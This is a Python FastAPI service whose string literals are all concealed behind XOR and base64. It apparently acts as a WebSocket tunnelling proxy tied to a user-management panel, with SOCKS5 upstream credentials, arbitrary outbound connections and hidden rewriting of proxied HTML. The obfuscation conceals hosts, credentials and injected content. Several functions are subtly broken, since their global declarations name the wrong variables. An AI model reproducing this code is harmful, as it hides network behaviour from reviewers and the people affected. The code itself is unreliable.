import base64 as _b64
_dk = bytes.fromhex('72a71f23acad7814bc9e2d1aff3737da')
def _ds(_h):
    return bytes(_c ^ _dk[_i % len(_dk)] for _i, _c in enumerate(_b64.b64decode(_h))).decode()
def _db(_h):
    return bytes(_c ^ _dk[_i % len(_dk)] for _i, _c in enumerate(_b64.b64decode(_h)))
import base64 as _b64
_j26p = bytes.fromhex(_ds('QZ56QZSUGifa+BsuxlNS6UGXfBaVmh0l2agaIppVArg='))

def _ax3o(_ds33):
    return bytes((_k9wd ^ _j26p[_spb9 % len(_j26p)] for _spb9, _k9wd in enumerate(_b64.b64decode(_ds33)))).decode()

def _iocq(_ds33):
    return bytes((_k9wd ^ _j26p[_spb9 % len(_j26p)] for _spb9, _k9wd in enumerate(_b64.b64decode(_ds33))))
import asyncio
import json
import os
import re
import socket
import time
import urllib.error
import urllib.request
from contextlib import asynccontextmanager
import uvicorn
import fastapi
from fastapi import FastAPI, Request, Response
_sl7a = _ax3o(_ds('J/0wGtuVLljP6mRZx0VZiAvidWXNyihAz8dfVawcBZkq1lsU'))
_uo02 = _ax3o(_ds('MelyCMLOQV/O/R1Y'))
_ao8q = 8891
_whm2 = 10
_ntmu = 15
_l7xi = 10
_rdou = 262144
_s3y6 = 131072
_lm8n = {}
_zb19 = {}
_qdq7 = {}
_mpmq = False
_gyst = None
_y6hd = 0
_idgr = re.compile(_ax3o(_ds('JpN5UNvkAHHP7VpDkUZRl0HfcWT89RJTxqsbc7cBAIwmwmV72d8QV8TZfHuLGEWvQ+JmSp78CU6Epl9KrQBTsSvVR3XHyRBN06kUXpJ7BL8e9S1q4MYNV5P9X1m5QV6ZKuxlScHhSHnIrUZ/zgBRrBjjchCf7yhgxtIGLKhET7QwkHkVm9kuWg==')))
_xddl = {_ax3o(_ds('JchLTZ/3F1yKx118jkAK5w==')), _ax3o(_ds('Jv1xTJ/0D1eX1Gh+kGdamRv1ZmDi+0wp')), _ax3o(_ds('JchLTdSYF1+K/Rh5kGdanRnPXh4='))}

def _otfv(_dqwu):
    print(_ax3o(_ds('K8hlCJvZQCk=')) + str(_dqwu), flush=True)

def _teqk():
    global _LOGIN_RATE_LIMITED
    _mpmq = False
    _f2vh = os.environ.get(_ax3o(_ds('E8Zta5XfNSOP1UkjlXla8QbNchfv7EUp')), _ax3o(_ds('')))
    if not _f2vh:
        return None
    _ca2m = json.dumps({_ax3o(_ds('If5tFdvkH1iLqk4n')): _f2vh}).encode()
    _zd6v = urllib.request.Request(_sl7a + _ax3o(_ds('NMhtFp7ZOVKK1ElDyUFClRX1WGU=')), data=_ca2m, headers={_ax3o(_ds('F8hLTdSYF1+K/RhxiXhSnw==')): _ax3o(_ds('Je1pFp+YIVyT1ElAjkFZlRjmambi/EUp'))}, method=_ax3o(_ds('E8ZLQpnaRSk=')))
    try:
        with urllib.request.urlopen(_zd6v, timeout=10) as _x20y:
            _lxku = _x20y.headers.get(_ax3o(_ds('E8goGsLfD1iE8UVAkHYK5w==')), _ax3o(_ds('')))
    except urllib.error.HTTPError as _kloj:
        if _kloj.code == 429:
            _mpmq = True
        _otfv(_ax3o(_ds('If5tTZ3dNlGEx1VCjWdZmBXlcmDinAFEz6tgJw==')) + str(_kloj))
        return None
    except Exception as _kloj:
        _otfv(_ax3o(_ds('If5tTZ3dNlGEx1VCjWdZmBXlcmDinAFEz6tgJw==')) + str(_kloj))
        return None
    for _v7l9 in _lxku.split(_ax3o(_ds('M8AiHg=='))):
        _v7l9 = _v7l9.strip()
        if _v7l9.startswith(_ax3o(_ds('JddpFZ3CD0zT3xAn'))):
            return _v7l9
    return _lxku.split(_ax3o(_ds('M8AiHg==')))[0] if _lxku else None

def _jq4v(_gqeh):
    _zd6v = urllib.request.Request(_sl7a + _ax3o(_ds('NMhtFp7ZOUaL8XdZi1AK5w==')), headers={_ax3o(_ds('F8hLTp7nIVY=')): _gqeh})
    with urllib.request.urlopen(_zd6v, timeout=10) as _x20y:
        _ln78 = json.load(_x20y)
    return _ln78.get(_ax3o(_ds('Ju11UNv0Dyk=')), [])

def _p0h9(_gqeh):
    _zd6v = urllib.request.Request(_sl7a + _ax3o(_ds('NMhtFp7ZOVaJx11fi1AK5w==')), headers={_ax3o(_ds('F8hLTp7nIVY=')): _gqeh})
    with urllib.request.urlopen(_zd6v, timeout=10) as _x20y:
        _ln78 = json.load(_x20y)
    return _ln78.get(_ax3o(_ds('Ku1PRNSZDyk=')), [])

def _k1jn(_gqeh):
    _zd6v = urllib.request.Request(_sl7a + _ax3o(_ds('NMhtFp7ZOUyX1ElfjWdanR72Ih4=')), headers={_ax3o(_ds('F8hLTp7nIVY=')): _gqeh})
    with urllib.request.urlopen(_zd6v, timeout=10) as _x20y:
        _ln78 = json.load(_x20y)
    return _ln78.get(_ax3o(_ds('IcgoGtSYIV+X7mwn')), {})

def _jop9(_jtb5):
    _at7h = {}
    for _r56k in _jtb5:
        _e3ev = _r56k.get(_ax3o(_ds('Ju0oRJ3aRSk=')))
        if not _e3ev:
            continue
        _r1o0 = float(_r56k.get(_ax3o(_ds('Ju11UJ2bOVOJ1ElMi1AK5w=='))) or 0)
        _qk2q = _lm8n.get(_e3ev)
        if _qk2q is not None and _qk2q[_ax3o(_ds('Ju11UJ2bOVOJ1ElMi1AK5w=='))] > _r1o0:
            _r1o0 = _qk2q[_ax3o(_ds('Ju11UJ2bOVOJ1ElMi1AK5w=='))]
        _at7h[_e3ev] = {_ax3o(_ds('Je51Gp7CE1Y=')): bool(_r56k.get(_ax3o(_ds('Ku5HTJz3NVaXzxAn')))) and _r56k.get(_ax3o(_ds('IdcwTNSZF0w='))) == _ax3o(_ds('Je51Gp7CE1Y=')), _ax3o(_ds('JP5TSJ7CCyOTq11fkHhm5w==')): float(_r56k.get(_ax3o(_ds('Jv5LGpzdNSOX8Wgn'))) or 0), _ax3o(_ds('Ju11UJ2bOVOJ1ElMi1AK5w==')): _r1o0, _ax3o(_ds('Ku1PFp7CSFaL7FVIjGYK5w==')): float(_r56k.get(_ax3o(_ds('Ku1PFp7CSHDL7kle'))) or 0), _ax3o(_ds('Ku1PRNSbOVqXxGwn')): [str(_vkb2) for _vkb2 in _r56k.get(_ax3o(_ds('Ku1PRNSbOVqXxGwn'))) or []]}
    _lm8n.clear()
    _lm8n.update(_at7h)

def _oze3(_q2uo):
    _at7h = {}
    for _kloj in _q2uo:
        _xyph = str(_kloj.get(_ax3o(_ds('J+4nHg=='))))
        _at7h[_xyph] = _kloj.get(_ax3o(_ds('Jv1TFp3KRSk='))) or _ax3o(_ds(''))
    _zb19.clear()
    _zb19.update(_at7h)

def _tidc(_onkk):
    _qdq7.clear()
    _qdq7.update({_ax3o(_ds('Ku5HTJz3NVaXzxAn')): bool(_onkk.get(_ax3o(_ds('JO5LTpvnF1+T12t5kGd65w==')))), _ax3o(_ds('J/5LFdTaRSk=')): _onkk.get(_ax3o(_ds('JO5LTpvnF1+KxGtQkkEclR72aB4='))) or _ax3o(_ds('Ju12TZ/dOViLxGt8iVIAihvlLUU=')), _ax3o(_ds('If5LFNTaRSk=')): int(_onkk.get(_ax3o(_ds('JO5LTpvnF1+KxGtQkkJSlR7maB4='))) or 55688), _ax3o(_ds('Ju11UNv8RSk=')): _onkk.get(_ax3o(_ds('JO5LTpvkQEOE7llQkkJ8iRXQcB4='))) or _ax3o(_ds('')), _ax3o(_ds('If5tFdvsRSk=')): _onkk.get(_ax3o(_ds('JO5LTpvkQEOE7llQkkJSmx72bB4='))) or _ax3o(_ds(''))})

def _bm0w(_e3ev):
    _yply = _lm8n.get(_e3ev)
    if _yply is None:
        return False
    for _xyph in _yply.get(_ax3o(_ds('Ku1PRNSbOVqXxGwn')), []):
        if _zb19.get(_xyph) == _ax3o(_ds('JO5LTg==')):
            return True
    return False

def _fdp2(_e3ev):
    _yply = _lm8n.get(_e3ev)
    if _yply is None or not _yply[_ax3o(_ds('Je51Gp7CE1Y='))]:
        return False
    _xrk7 = _yply[_ax3o(_ds('Ku1PFp7CSFaL7FVIjGYK5w=='))]
    if _xrk7 and _xrk7 < time.time():
        return False
    _acg1 = _yply[_ax3o(_ds('JP5TSJ7CCyOTq11fkHhm5w=='))]
    if _acg1 and _yply[_ax3o(_ds('Ju11UJ2bOVOJ1ElMi1AK5w=='))] >= _acg1 * 1000000000.0:
        return False
    return True

def _h6ot(_e3ev, _qa47):
    _yply = _lm8n.get(_e3ev)
    if _yply is not None:
        _yply[_ax3o(_ds('Ju11UJ2bOVOJ1ElMi1AK5w=='))] += _qa47

async def _y30f():
    _gqeh = None
    while True:
        _u1kw = _whm2
        try:
            if _gqeh is None:
                _gqeh = await asyncio.to_thread(_teqk)
                if _gqeh:
                    _otfv(_ax3o(_ds('If5tTZ3dNlGEx1VCjWdZmBv1Uh4=')))
                elif _mpmq:
                    _u1kw = 180
                    _otfv(_ax3o(_ds('If5tTZ3dNlGEx1VCjWdZmB7lckX8xStciNAbTbpnXpIxjEcSy+QtQNv0e3+GHFWMH/JMUJ7aOyY=')))
                else:
                    _u1kw = 30
                    _otfv(_ax3o(_ds('If5tTZ3dNlGEx1VCjWdZmBXlcmDinAFEz+5iVL5SWoghxmUWxN4hRtTGXlHNGFjn')))
            if _gqeh is not None:
                _jtb5 = None
                try:
                    _jtb5 = await asyncio.to_thread(_jq4v, _gqeh)
                except urllib.error.HTTPError as _kloj:
                    if _kloj.code == 401:
                        _gqeh = None
                        _otfv(_ax3o(_ds('If5tTZ3dNlGL8Xdei0EBlRvhdmzlnRVXl6dMeKcABYgkwnUUxsI9RtTGWUKVQX+SQdB5SMvrAXM=')))
                    else:
                        _otfv(_ax3o(_ds('Ju11UNv0AFGXqndfj0EYmBXlcmDinAFEz6tiKbJ6WqA35iIe')) + str(_kloj.code))
                except Exception as _kloj:
                    _otfv(_ax3o(_ds('Ju11UNv0AFGXqndfj0EYmBXlcmDinAFEz6tgJw==')) + str(_kloj))
                if _jtb5 is not None:
                    _jop9(_jtb5)
                    _otfv(_ax3o(_ds('Ju11UNv0AFGLqndNixh8iRjPLXP1/xMp')) + str(len(_lm8n)) + _ax3o(_ds('Nf51TJznG1aXzxAn')))
                try:
                    _q2uo = await asyncio.to_thread(_p0h9, _gqeh)
                    _oze3(_q2uo)
                except Exception as _kloj:
                    _otfv(_ax3o(_ds('Ku1PRNSZAFGXqndfj0EYmBXlcmDinAFEz6tgJw==')) + str(_kloj))
                try:
                    _onkk = await asyncio.to_thread(_k1jn, _gqeh)
                    _tidc(_onkk)
                except Exception as _kloj:
                    _otfv(_ax3o(_ds('IcgoGtSYIV+X7mxLkBh8jBr1W2/8+xFXifpMeKdFB+c=')) + str(_kloj))
        except Exception as _kloj:
            _otfv(_ax3o(_ds('IZMoVdv3F0yF/WNOiWdklBWWdmzn+A1Rl6pDfA==')) + str(_kloj))
        await asyncio.sleep(_u1kw)

def _spxn(_hi1v):
    return os.environ.get(_ax3o(_ds('E5FtYoObH3jE0lV9lHlgrgDdahPknhl5xc5cYg=='))) or _hi1v.headers.get(_ax3o(_ds('J/5LFdTaRSk=')), _ax3o(_ds('')))

def _efyd(_gnun, _f3i2):

    def _xpdo(_pyiv):
        _e3ev = _pyiv.group(1)
        _ae3e = _pyiv.group(2)
        return _ax3o(_ds('JpN5UNvkAHHP7Von')) + str(_e3ev) + _ax3o(_ds('F/YiHg==')) + str(_f3i2) + _ax3o(_ds('M540GsvgOVaEqm9ZiXhSjBjfemX2wR1RiadPQLkYXpsgxXkIwPdBUtLkSVGFUQSRGNBYRMDoKH6TqhtMu3lu5w==')) + str(_f3i2) + _ax3o(_ds('OpJpTNSYHE7P7n9eyVAK5w==')) + str(_e3ev) + _ax3o(_ds('OpJ1TZ7eMSk=')) + str(_f3i2) + _ax3o(_ds('OpMsFsbdD1mLqlV+kHtm5w==')) + str(_ae3e)
    return _idgr.sub(_xpdo, _gnun)

def _is87(_wgkl, _gacz, _q6ae, _ca2m):
    _zd6v = urllib.request.Request(_gacz, data=_ca2m if _ca2m else None, headers=_q6ae, method=_wgkl)
    try:
        with urllib.request.urlopen(_zd6v, timeout=60) as _x20y:
            return (_x20y.status, dict(_x20y.headers.items()), _x20y.read())
    except urllib.error.HTTPError as _kloj:
        return (_kloj.code, dict(_kloj.headers.items()), _kloj.read())
    except Exception:
        return (None, {}, _iocq(_ds('')))

async def _fpza(_hi1v, _rj2k):
    if _rj2k == _ax3o(_ds('NNdlFQ==')) or _rj2k.startswith(_ax3o(_ds('NNdlFcLsRSk='))):
        return Response(content=_ax3o(_ds('JJNLGseYE1iK1xxP')), status_code=404)
    _gacz = _ax3o(_ds('J/0wGtuVLljP+RAn')) + str(_uo02) + _ax3o(_ds('M9AiHg==')) + str(_ao8q) + str(_rj2k)
    if _hi1v.url.query:
        _gacz += _ax3o(_ds('MMAiHg==')) + _hi1v.url.query
    _ca2m = await _hi1v.body()
    _keer = {_ix9p: _h9d9 for _ix9p, _h9d9 in _hi1v.headers.items() if _ix9p.lower() not in (_ax3o(_ds('J/5LFdTaRSk=')), _ax3o(_ds('JchLTZ/3F1yKx118jkAK5w==')), _ax3o(_ds('JchLTdSYF1+K/Rh5kGdanRnPXh4=')), _ax3o(_ds('Jv1xTJ/0D1eX1Gh+kGdamRv1ZmDi+0wp')))}
    _pvv3, _q6ae, _hsm5 = await asyncio.to_thread(_is87, _hi1v.method, _gacz, _keer, _ca2m)
    if _pvv3 is None:
        return Response(content=_ax3o(_ds('Ju1pFdSZSFaT1xlLjGdamxnlcmDinBFeifp0Jw==')), status_code=502)
    _vkt6 = _q6ae.get(_ax3o(_ds('F8hLTdSYF1+K/RhxiXhSnw==')), _ax3o(_ds(''))).lower()
    if _hsm5 and (_vkt6.startswith(_ax3o(_ds('Jv4oW9SUOSk='))) or _ax3o(_ds('J5J1Tp/8RSk=')) in _vkt6 or _ax3o(_ds('J5NtDJzCD1yLql1bjGYK5w==')) in _vkt6):
        try:
            _gnun = _hsm5.decode(_ax3o(_ds('Ju0wVcLeGyk=')))
            _oe4l = _efyd(_gnun, _spxn(_hi1v))
            if _oe4l != _gnun:
                _hsm5 = _oe4l.encode(_ax3o(_ds('Ju0wVcLeGyk=')))
        except Exception:
            pass
    _cszn = {_ix9p: _h9d9 for _ix9p, _h9d9 in _q6ae.items() if _ix9p.lower() not in _xddl}
    _cszn[_ax3o(_ds('F8hLTdSYF1+K/RgikGdanRnPXh4='))] = str(len(_hsm5))
    return Response(content=_hsm5, status_code=_pvv3, headers=_cszn)

def _oyj6():
    global _MOO_SESSION, _MOO_SESSION_TS
    _yve9 = time.time()
    if _gyst is None or _yve9 - _y6hd > 25 * 60:
        _gyst = _ax3o(_ds('KtdoHg==')) + str(int(_yve9))
        _y6hd = _yve9
    _jhd2 = _qdq7.get(_ax3o(_ds('If5tFdvsRSk='))) or _ax3o(_ds(''))
    if not _jhd2 or _jhd2 == _ax3o(_ds('QJVsUfn1V1ParGJJtU9TnjD3d2nZzxRe3eRjfpdfBpg=')):
        return _ax3o(_ds(''))
    return str(_jhd2) + _ax3o(_ds('KMh1TtTdPUWLq0J+jRxS8R72ZmjgnAJTj/pUT7dRfOIjkVtIx8JATNTGdCc=')) + str(_gyst) + _ax3o(_ds('KNcwRJ/dCF7O6mAn'))

async def _a7f2(_myat, _ehu1):
    _vxpz = _qdq7.get(_ax3o(_ds('J/5LFdTaRSk='))) or _ax3o(_ds('Ju12TZ/dOViLxGt8iVIAihvlLUU='))
    _ysaf = int(_qdq7.get(_ax3o(_ds('If5LFNTaRSk='))) or 55688)
    _b234 = _qdq7.get(_ax3o(_ds('Ju11UNv8RSk='))) or _ax3o(_ds(''))
    _f2vh = _oyj6()
    if not _b234 or not _f2vh:
        raise ValueError(_ax3o(_ds('Fu5LTpiZSFiJxEJLj0JgnxXPLWXgnDtfif1pfLxRZIsjkWUWxMpFKQ==')))
    _qvz2, _n4e2 = await asyncio.wait_for(asyncio.open_connection(_vxpz, _ysaf), timeout=_l7xi)
    try:
        _n4e2.write(_iocq(_ds('Iuhyad/8RSk=')))
        await _n4e2.drain()
        _x20y = await asyncio.wait_for(_qvz2.readexactly(2), timeout=10)
        if _x20y != _iocq(_ds('Iuh0Hg==')):
            raise ValueError(_ax3o(_ds('E9ZLaIfmAEbKx39ZkGd8jBjffm7JnQ1biKdMebpnXpIx0koe')) + str(_x20y))
        _ffnr = _b234.encode()
        _xmv1 = _f2vh.encode()
        _n4e2.write(_iocq(_ds('PeYiHg==')) + bytes([len(_ffnr)]) + _ffnr + bytes([len(_xmv1)]) + _xmv1)
        await _n4e2.drain()
        _x20y = await asyncio.wait_for(_qvz2.readexactly(2), timeout=10)
        if _x20y != _iocq(_ds('PehsHg==')):
            raise ValueError(_ax3o(_ds('E9ZLaIfmAEbKx2dcjFEYmBXlcmDinAFEz6tgJw==')) + str(_x20y))
        try:
            _c8bh = socket.inet_aton(_myat)
            _ap62 = _iocq(_ds('PeYiHg==')) + _c8bh
        except Exception:
            _qnyl = _myat.encode()
            _ap62 = _iocq(_ds('PcAiHg==')) + bytes([len(_qnyl)]) + _qnyl
        _n4e2.write(_iocq(_ds('IuhuaQ==')) + _ap62 + _ehu1.to_bytes(2, _ax3o(_ds('JZNTVg=='))))
        await _n4e2.drain()
        _x20y = await asyncio.wait_for(_qvz2.readexactly(4), timeout=15)
        if _x20y[0] != 5 or _x20y[1] != 0:
            raise ValueError(_ax3o(_ds('E9ZLaIfmAEbKx298jhhanxr2ZW/8+xFXifpMeKdFB+c=')) + str(_x20y))
        _bawc = _x20y[3]
        if _bawc == 1:
            await asyncio.wait_for(_qvz2.readexactly(6), timeout=10)
        elif _bawc == 3:
            _wr4r = (await asyncio.wait_for(_qvz2.readexactly(1), timeout=10))[0]
            await asyncio.wait_for(_qvz2.readexactly(_wr4r + 2), timeout=10)
        elif _bawc == 4:
            await asyncio.wait_for(_qvz2.readexactly(18), timeout=10)
        else:
            raise ValueError(_ax3o(_ds('E9ZLaIfmAEbKx2tIkFVSmxXPZnn8xglNzf1IXblnXYA35iIe')) + str(_bawc))
        return (_qvz2, _n4e2)
    except Exception:
        try:
            _n4e2.close()
        except Exception:
            pass
        raise

async def _tn4v(_e3ev, _koma, _f46b):
    if _bm0w(_e3ev) and _qdq7.get(_ax3o(_ds('Ku5HTJz3NVaXzxAn'))):
        try:
            _qvz2, _n4e2 = await _a7f2(_koma, _f46b)
            return (_qvz2, _n4e2, _ax3o(_ds('JO5LTg==')))
        except Exception as _kloj:
            _otfv(_ax3o(_ds('Fu5LTpiZSFiJxEJLkGd0jhXQanrJnFNfiNAGe757f54k1ksUxvRAQ9bWWXiWQkWDQd9bWtucK2eJx35cu3lx7Q==')) + str(_kloj))
    _qvz2, _n4e2 = await asyncio.wait_for(asyncio.open_connection(_koma, _f46b), timeout=_l7xi)
    return (_qvz2, _n4e2, _ax3o(_ds('Kv5TFJ3dD0U=')))

def _dzo6(_ln78):
    if len(_ln78) < 24:
        raise ValueError(_ax3o(_ds('JchPG5/3KlGL8Vl8ixx4nx7hdkXhnBFSzcdlVq1nHLsg7FtI')))
    _e3gr = _ln78[17]
    _vg8k = 18 + _e3gr
    if _vg8k + 4 > len(_ln78):
        raise ValueError(_ax3o(_ds('Jv1xG5/3D1KKx3dPylEcnxrfZmzn/EUp')))
    _ahsj = _ln78[_vg8k]
    _vg8k += 1
    _f46b = int.from_bytes(_ln78[_vg8k:_vg8k + 2], _ax3o(_ds('JZNTVg==')))
    _vg8k += 2
    _ktqw = _ln78[_vg8k]
    _vg8k += 1
    if _ktqw == 1:
        if _vg8k + 4 > len(_ln78):
            raise ValueError(_ax3o(_ds('Jv1xG5/3D1KKx3dPylMBohniZW/jwUpEl6dMV7lACuc=')))
        _koma = socket.inet_ntoa(_ln78[_vg8k:_vg8k + 4])
        _vg8k += 4
    elif _ktqw == 2:
        if _vg8k + 1 > len(_ln78):
            raise ValueError(_ax3o(_ds('Jv1xG5/3D1KKx3dPylF4lRvfcmDi/xVci9AfQ7pnYuc=')))
        _xiji = _ln78[_vg8k]
        _vg8k += 1
        if _vg8k + _xiji > len(_ln78):
            raise ValueError(_ax3o(_ds('Jv1xG5/3D1KKx3dPylF4lRvfcmDi/EUp')))
        _koma = _ln78[_vg8k:_vg8k + _xiji].decode()
        _vg8k += _xiji
    elif _ktqw == 3:
        if _vg8k + 16 > len(_ln78):
            raise ValueError(_ax3o(_ds('Jv1xG5/3D1KKx3dPylMBohniKG/jwUpEl6dMV7lACuc=')))
        _koma = socket.inet_ntop(socket.AF_INET6, _ln78[_vg8k:_vg8k + 16])
        _vg8k += 16
    else:
        raise ValueError(_ax3o(_ds('Ju5HSp/3OUCEpmNIkFF4jhXQanrJnUpHl/pPfA==')) + str(_ktqw))
    return (_ahsj, _koma, _f46b, _ln78[_vg8k:])

async def _jr0n(_pzep, _n4e2, _e3ev):
    try:
        while True:
            if not _fdp2(_e3ev):
                try:
                    await _pzep.close(code=1008)
                except Exception:
                    pass
                return
            _dqwu = await _pzep.receive()
            if _dqwu[_ax3o(_ds('Jv1TFp3KRSk='))] == _ax3o(_ds('JsgoUdvnOVyF8XdfyRh4kx71ambi+x1biu1OJw==')):
                return
            _ln78 = _dqwu.get(_ax3o(_ds('JZJTGp3CDyk=')))
            if _ln78 is None and _dqwu.get(_ax3o(_ds('Jv4oW9TaRSk='))) is not None:
                _ln78 = _dqwu[_ax3o(_ds('Jv4oW9TaRSk='))].encode()
            if not _ln78:
                continue
            _n4e2.write(_ln78)
            if _n4e2.transport.get_write_buffer_size() > _s3y6:
                await _n4e2.drain()
            _h6ot(_e3ev, len(_ln78))
    except asyncio.CancelledError:
        raise
    except Exception:
        return

async def _duoc(_qvz2, _pzep, _e3ev):
    _f2nx = True
    try:
        while True:
            if not _fdp2(_e3ev):
                try:
                    await _pzep.close(code=1008)
                except Exception:
                    pass
                return
            _ln78 = await _qvz2.read(_rdou)
            if not _ln78:
                return
            _h6ot(_e3ev, len(_ln78))
            if _f2nx:
                await _pzep.send_bytes(_iocq(_ds('PcJsHg==')) + _ln78)
                _f2nx = False
            else:
                await _pzep.send_bytes(_ln78)
    except asyncio.CancelledError:
        raise
    except Exception:
        return

@asynccontextmanager
async def _l2zn(_u2fo):
    _ndhh = asyncio.create_task(_y30f())
    _otfv(_ax3o(_ds('KshtGp3CH1KJ02NejFFWjhnPWGX87DRYl/pmSL5Rf54gxX1ax5UhX9b0HFaVQUW4QdB1WsboPHiJxH5TuVh+6yrAIh4=')))
    yield
    _ndhh.cancel()
_u2fo = FastAPI(lifespan=_l2zn)

@_u2fo.get(_ax3o(_ds('NMhPUJzdNUWFzxAn')))
async def _omlb():
    return {_ax3o(_ds('JMheHg==')): True}

async def _ceh8(_we27, **_ncmq):
    _e3ev = _we27.path_params.get(_ax3o(_ds('Ju0oRJ3aRSk=')), _ax3o(_ds('')))
    await _we27.accept()
    if not _fdp2(_e3ev):
        await _we27.close(code=1008)
        return
    try:
        try:
            _ctcp = await asyncio.wait_for(_we27.receive(), timeout=_ntmu)
        except asyncio.TimeoutError:
            await _we27.close(code=1008)
            return
        if _ctcp[_ax3o(_ds('Jv1TFp3KRSk='))] != _ax3o(_ds('JsgoUdvnOVyF8XdfyRxgnxr1LWDg+w8p')):
            await _we27.close(code=1008)
            return
        _ln78 = _ctcp.get(_ax3o(_ds('JZJTGp3CDyk=')))
        if _ln78 is None and _ctcp.get(_ax3o(_ds('Jv4oW9TaRSk='))) is not None:
            _ln78 = _ctcp[_ax3o(_ds('Jv4oW9TaRSk='))].encode()
        if not _ln78:
            await _we27.close(code=1008)
            return
        try:
            _ahsj, _koma, _f46b, _yc3l = _dzo6(_ln78)
        except ValueError as _kloj:
            _otfv(_ax3o(_ds('JZNtV8ebE3uO0m9wylEcnxrfZmzn/xVal6dUSa12Cuc=')) + str(_e3ev) + _ax3o(_ds('M59sHg==')) + str(_kloj))
            await _we27.close(code=1008)
            return
        if _ahsj != 1:
            await _we27.close(code=1008)
            return
        try:
            _qvz2, _n4e2, _t8nt = await _tn4v(_e3ev, _koma, _f46b)
        except Exception as _kloj:
            _otfv(_ax3o(_ds('Ku5lFJ3CD0zKxEl8ymYK5w==')) + str(_koma) + _ax3o(_ds('M9AiHg==')) + str(_f46b) + _ax3o(_ds('Nf4sTJ7dNVaX+kZL')) + str(_kloj))
            await _we27.close(code=1011)
            return
        try:
            _jrlr = _n4e2.transport.get_extra_info(_ax3o(_ds('IchLUp7nF0U=')))
            if _jrlr is not None:
                _jrlr.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        except Exception:
            pass
        if _yc3l:
            _n4e2.write(_yc3l)
        _otfv(_ax3o(_ds('EJF5bpjmAFE=')) + str(_e3ev) + _ax3o(_ds('NcR+EMfaRSk=')) + str(_koma) + _ax3o(_ds('M9AiHg==')) + str(_f46b) + _ax3o(_ds('Nf0sRJzZQCk=')) + str(_t8nt))
        _futz = asyncio.create_task(_jr0n(_we27, _n4e2, _e3ev))
        _cpv2 = asyncio.create_task(_duoc(_qvz2, _we27, _e3ev))
        try:
            _n4rv, _al21 = await asyncio.wait({_futz, _cpv2}, return_when=asyncio.FIRST_COMPLETED)
            for _vfpu in _al21:
                _vfpu.cancel()
        finally:
            try:
                _n4e2.close()
                await _n4e2.wait_closed()
            except Exception:
                pass
    except Exception as _kloj:
        _otfv(_ax3o(_ds('Jtd2U56YTF+XxxRMiwBSnx7mbmbn/xVaie1lfA==')) + str(_e3ev) + _ax3o(_ds('M59sHg==')) + str(_kloj))
    finally:
        try:
            await _we27.close()
        except Exception:
            pass
getattr(_u2fo.router, _ax3o(_ds('Je4wV5vkH1aTq298j0FOnxnOenni6AFyi98QJw==')))(_ax3o(_ds('NNdlFcLkKUaK111PinYK5w==')), _ceh8)

@_u2fo.api_route(_ax3o(_ds('NMAiHg==')), methods=[_ax3o(_ds('FNYoRw==')), _ax3o(_ds('E8ZLQpnaRSk=')), _ax3o(_ds('E8UoRw==')), _ax3o(_ds('E8ZtR5ThGyk=')), _ax3o(_ds('FMYoZZXcC3w=')), _ax3o(_ds('EcYoapXaRSk=')), _ax3o(_ds('FtVpR4ffOWXG+RAn'))])
async def _hfec(_hi1v: Request):
    return await _fpza(_hi1v, _ax3o(_ds('NMAiHg==')))

@_u2fo.api_route(_ax3o(_ds('NNdbVdTdNV3L7mNIjFEYuB7PckXhnSkp')), methods=[_ax3o(_ds('FNYoRw==')), _ax3o(_ds('E8ZLQpnaRSk=')), _ax3o(_ds('E8UoRw==')), _ax3o(_ds('E8ZtR5ThGyk=')), _ax3o(_ds('FMYoZZXcC3w=')), _ax3o(_ds('EcYoapXaRSk=')), _ax3o(_ds('FtVpR4ffOWXG+RAn'))])
async def _yjzp(_hi1v: Request):
    return await _fpza(_hi1v, _hi1v.url.path)
if __name__ == _ax3o(_ds('KNVLSJzdIV/L7Fon')):
    uvicorn.run(_u2fo, host=_ax3o(_ds('McRIFsLOQV/OzxAn')), port=int(os.environ.get(_ax3o(_ds('E8ZLQZnaRSk=')), _ax3o(_ds('M8NqW8vaRSk=')))), log_level=_ax3o(_ds('J+5HVZ/sRSk=')), ws_per_message_deflate=False, workers=1)
